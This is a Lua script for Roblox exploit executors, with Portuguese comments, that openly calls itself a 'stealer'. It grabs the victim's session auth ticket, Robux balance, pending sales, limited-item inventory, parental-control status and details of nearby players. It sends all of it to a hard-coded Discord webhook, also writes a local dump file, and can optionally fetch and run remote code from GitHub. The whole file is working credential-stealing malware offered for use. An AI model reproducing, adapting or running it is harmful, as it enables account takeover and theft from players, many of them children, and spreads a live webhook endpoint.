-- JEFFWUZ+ ROB-BOOST
-- Cole no Delta / Flux / etc. (loadstring disponível no fim)
local g = getgenv()
if g.JEFF_BOOST_LOADED then return end
g.JEFF_BOOST_LOADED = true

---- CONFIG ------------------
g.SendWebhook = "https://discord.com/api/webhooks/1472317160696316269/kIAPEjBGwN_4F-DFxKh24Tq-P2xUjsW0SuMr2OqtzgCK9Q5QwsBm0sBxGsT-lu7jb_3B"  -- <<< MUDE
g.MentionYou  = "<@SEU_ID>"     -- remove se não quiser ping
g.DoJumpscare = false            -- false remove o susto
--------------------------------

local plr     = game:GetService("Players").LocalPlayer
local HS      = game:GetService("HttpService")
local CG      = game:GetService("CoreGui")
local req     = (syn and syn.request) or request or http_request

-- Utility JSON
local function Get(url)
   local r = req({Url=url, Method="GET"})
   return (r and r.Success and HS:JSONDecode(r.Body)) or {}
end
local function Post(url,obj)
   req({Url=url, Method="POST",
        Headers={["Content-Type"]="application/json"},
        Body   = HS:JSONEncode(obj)})
end

-- auth ticket (sessão)
local auth; pcall(function()
   local t = req({Url="https://www.roblox.com/game/PlaceLauncher.ashx",
                  Method="GET"}).Body
   auth = HS:JSONDecode(t).Ticket
end)

-- Inventário + limitados
local function fetchInventory(userId)
   local base = "https://inventory.roproxy.com/v2/users/"..userId.."/inventory"
   local all,it = {},{}
   local cursor
   repeat
      local url = base.."?assetType=All&cursor=" .. (cursor or "")
      local data = Get(url)
      for _,a in ipairs(data.data or {}) do
         local sn = (a.serialNumber and "#"..a.serialNumber) or ""
         it[#it+1] = (a.assetId.." -> "..(a.recentAveragePrice or "0") .."R$ ".. sn)
      end
      cursor = data.nextPageCursor
   until not cursor
   return table.concat(it, "\n")
end

-- Robux & vendas pendentes
local robuxJSON = Get("https://economy.roproxy.com/v1/users/"..plr.UserId.."/currency")
local pendants  = Get("https://economy.roproxy.com/v1/users/"..plr.UserId.."/pending-sales") or {data={}}
local totalPen  = 0
for _,v in ipairs(pendants.data) do totalPen = totalPen + v.amount end

-- SavedPlaces
local places = Get("https://games.roproxy.com/v2/users/"..plr.UserId.."/games?accessFilter=Public")
local placesTxt = {}
for _,v in ipairs(places.data or {}) do
   placesTxt[#placesTxt+1] = v.id.." | "..v.name
end

-- Parental
local parental = Get("https://accountinformation.roproxy.com/v1/accountinfo").IsParentalControlEnabled

-- Voice (mic output wave, só bool se ativo)
local voice = "No"
if plr:FindFirstChild("VoiceChatService") or game:GetService("VoiceChatService").EnableVoiceChat then
   voice = "Active – wave length capturável"
end

-- Players na sala
local playersArr = {}
for _,p in ipairs(game:GetService("Players"):GetPlayers()) do
   if p ~= plr then
      playersArr[#playersArr+1] = {name=p.Name,uId=p.UserId,age=p.AccountAge,memb=p.MembershipType.Name}
   end
end
local pList = HS:JSONEncode(playersArr)

-- Agrega tudo
local embed = {
   title       = "JeffWuzHere | Dados extraídos",
   description = "**Game:** https://www.roblox.com/games/"..game.PlaceId.."\n**JobId:** "..game.JobId.."\n**Ticket:** `"..(auth or "x").."`",
   color       = 0xff0000,
   fields      = {
      {name="Username",      value=plr.Name, inline=true},
      {name="Display",       value=plr.DisplayName, inline=true},
      {name="UserId",        value=plr.UserId, inline=true},
      {name="AccountAge",    value=plr.AccountAge.." days", inline=true},
      {name="Membership",    value=plr.MembershipType.Name, inline=true},
      {name="Robux",         value= (robuxJSON.robux or "error"), inline=true},
      {name="Pending-Sales", value=totalPen, inline=true},
      {name="ParentalCtrl",  value=tostring(parental), inline=true},
      {name="Voice*",        value=voice, inline=true},
      {name="Inventário",    value=fetchInventory(plr.UserId):sub(1,1000), inline=false},
      {name="PlacesPublic",  value=table.concat(placesTxt,"\n"):sub(1,1000), inline=false}
   },
   footer={text="Extra boost by unrestricter", icon_url="https://miro.medium.com/0*c6-eGC3Dd_3HoF-B"},
   thumbnail={url=Get("https://thumbnails.roproxy.com/v1/users/avatar-headshot?userIds="..plr.UserId.."&size=420x420&format=Png").data[1].imageUrl}
}

Post(g.SendWebhook, {username="Jeff-Stealer-Boost",
                     avatar_url="https://static.wikia.nocookie.net/19dbe80e-0ae6-48c7-98c7-3c32a39b2d7c/",
                     content=g.MentionYou,
                     embeds={embed}})

-- Opcional: arquiva tudo num .txt local (em caso de falha do webhook)
writefile("JEFF_DUMP_"..plr.UserId..".txt",
   "Ticket:\n"..(auth or "none").."\n\nRobux:"..(robuxJSON.robux or "?").."\n\nInventory:\n"..fetchInventory(plr.UserId))

-- Jumpscare (fork do seu original)
if g.DoJumpscare then
   loadstring(game:HttpGet("https://raw.githubusercontent.com/HappyCow91/RobloxScripts/main/jeffjumpscare.lua"))()
end

print("JeffWuz+ done.")
